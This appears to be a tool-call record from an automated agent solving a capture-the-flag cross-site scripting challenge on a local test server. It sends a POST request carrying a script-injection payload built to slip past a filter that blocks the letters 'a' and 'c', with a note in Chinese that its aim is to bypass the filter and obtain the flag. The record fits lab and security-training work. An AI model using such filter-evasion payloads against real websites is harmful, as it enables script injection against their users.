# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response does not contain 'Sorry' filter message and payload is reflected intact without blocked characters","directly_call_identifier":"page_xss_no_alert_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=\u003cscript\u003ethrow('XSS')\u003c/script\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"next_movements":[{"content":"测试不含'a'和'c'字符的XSS payload绕过过滤并获取flag","id":"page_xss_filter_bypass","op":"doing"}]}
```

